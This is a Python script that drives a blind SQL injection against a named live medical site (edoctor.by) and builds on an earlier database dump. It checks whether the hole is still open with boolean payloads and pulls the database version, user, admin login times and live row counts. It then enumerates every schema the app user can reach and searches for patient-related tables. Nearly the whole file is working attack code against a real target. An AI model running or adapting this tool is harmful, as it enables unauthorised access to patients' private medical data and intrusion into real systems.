"""Liveness / capability probe for the F-13 target (edoctor.by, db bslby_edoctor).

Stages
  a  transport + blind-oracle liveness (is the hole still open?)
  b  live row counts vs. the captured schema (data drift since the dump)
  c  freshness: newest timestamps found in the live tables
  d  scope: other schemas on the same MySQL server, and any patient-like
     table anywhere the app user can see

Usage:  python3 liveness.py [a|b|c|d|all]
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from oracle import Client  # noqa: E402

HERE = os.path.dirname(os.path.abspath(__file__))
DATA = os.path.join(os.path.dirname(HERE), '..', 'data', 'edoctor')

PATIENT_RE = ('patient|zapis|priem|appointment|medic|bolnik|klinika|'
              'uslug|doctor|vrach|anket|medcard|istori|rezerv')


def probe_len(c, idval):
    """Rendered response length for a raw `id` value (None on transport error)."""
    try:
        return c.news_len(idval)
    except Exception as e:
        return 'ERR:%s' % e


def stage_a(c):
    out = {'checked_at': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}
    try:
        body = c.request('GET', '/')
        out['get_root_bytes'] = len(body)
        out['site_alive'] = len(body) > 500
    except Exception as e:
        out['site_alive'] = False
        out['get_root_error'] = str(e)

    out['id_1'] = probe_len(c, '1')
    out['id_1_and_true'] = probe_len(c, '1 AND (1=1)')
    out['id_1_and_false'] = probe_len(c, '1 AND (1=2)')
    out['blind_open'] = (
        isinstance(out['id_1_and_true'], int)
        and isinstance(out['id_1_and_false'], int)
        and out['id_1_and_true'] > 100
        and out['id_1_and_false'] <= 100
    )
    out['subquery_ok'] = probe_len(c, '1 AND (SELECT 1)=1')
    out['error_channel'] = probe_len(c, '1 AND (SELECT COUNT(*) FROM information_schema.tables)>0')
    if out['blind_open']:
        out['db_version'] = c.extract('(SELECT VERSION())', maxlen=40)
        out['current_db'] = c.extract('(SELECT DATABASE())', maxlen=60)
        out['db_user'] = c.extract('(SELECT CURRENT_USER())', maxlen=60)
    out['requests'] = c.requests
    out['challenges'] = c.challenges
    out['errors'] = c.errors
    return out


def stage_b(c):
    """Live row counts for every table captured in the dump."""
    with open(os.path.join(DATA, 'schema.json')) as fh:
        schema = json.load(fh)
    drift = []
    t0 = time.time()
    for i, (table, meta) in enumerate(schema.items()):
        dumped = meta.get('rows', 0)
        try:
            live = c.count('(SELECT COUNT(*) FROM `%s`)' % table)
        except Exception as e:
            live = 'ERR:%s' % e
        drift.append({'table': table, 'dumped': dumped, 'live': live})
        print('  [%2d/%d] %-32s dumped=%-7s live=%s'
              % (i + 1, len(schema), table, dumped, live), flush=True)
    return {'tables': drift, 'seconds': round(time.time() - t0, 1)}


def stage_c(c):
    """Freshness: newest values in the tables that carry timestamps."""
    out = {}
    probes = [
        ('ks_be_sessions.login_time', '(SELECT MAX(login_time) FROM ks_be_sessions)'),
        ('ks_fe_users.last_visit', '(SELECT MAX(last_visit) FROM ks_fe_users)'),
        ('ks_fe_users.add_data', '(SELECT MAX(add_data) FROM ks_fe_users)'),
        ('ks_news.data', '(SELECT MAX(`data`) FROM ks_news)'),
        ('ks_be_users.max_id', '(SELECT MAX(id) FROM ks_be_users)'),
        ('ks_fe_users.max_id', '(SELECT MAX(id) FROM ks_fe_users)'),
        ('ks_spam.max_id', '(SELECT MAX(id) FROM ks_spam)'),
        ('ks_counter_search.max_count', '(SELECT MAX(`count`) FROM ks_counter_search)'),
    ]
    for label, expr in probes:
        try:
            out[label] = c.extract(expr, maxlen=40)
        except Exception as e:
            out[label] = 'ERR:%s' % e
    try:
        ts = c.extract('(SELECT MAX(login_time) FROM ks_be_sessions)', maxlen=20)
        if ts.isdigit():
            out['last_admin_login_utc'] = time.strftime('%Y-%m-%d %H:%M:%S', time.gmtime(int(ts)))
        else:
            out['last_admin_login_utc'] = ts
    except Exception as e:
        out['last_admin_login_utc'] = 'ERR:%s' % e
    return out


def stage_d(c):
    """Scope: what else can this MySQL user see, and is there patient data anywhere."""
    out = {}
    out['schemas'] = c.extract(
        '(SELECT GROUP_CONCAT(schema_name ORDER BY schema_name SEPARATOR 0x2C) '
        'FROM information_schema.schemata)', maxlen=600)
    out['table_count_all_schemas'] = c.count(
        '(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema NOT IN '
        '(\'information_schema\',\'mysql\',\'performance_schema\',\'sys\'))')
    out['tables_outside_current_db'] = c.extract(
        '(SELECT GROUP_CONCAT(CONCAT(table_schema,0x2E,table_name) ORDER BY table_schema,table_name '
        'SEPARATOR 0x2C) FROM information_schema.tables WHERE table_schema NOT IN '
        '(\'information_schema\',\'mysql\',\'performance_schema\',\'sys\',\'bslby_edoctor\'))', maxlen=4000)
    out['tables_in_current_db'] = c.count(
        '(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=DATABASE())')
    out['patient_like_tables'] = c.extract(
        '(SELECT GROUP_CONCAT(CONCAT(table_schema,0x2E,table_name) SEPARATOR 0x2C) '
        'FROM information_schema.tables WHERE CONCAT(table_schema,table_name) REGEXP \''
        + PATIENT_RE + '\')', maxlen=3000)
    return out


def main():
    stage = sys.argv[1] if len(sys.argv) > 1 else 'all'
    c = Client()
    result = {}
    stages = ['a', 'b', 'c', 'd'] if stage == 'all' else [stage]
    fns = {'a': stage_a, 'b': stage_b, 'c': stage_c, 'd': stage_d}
    for s in stages:
        print('--- stage %s ---' % s, flush=True)
        t0 = time.time()
        result[s] = fns[s](c)
        print('stage %s done in %.1fs' % (s, time.time() - t0), flush=True)
    print(json.dumps(result, ensure_ascii=False, indent=2))


if __name__ == '__main__':
    main()
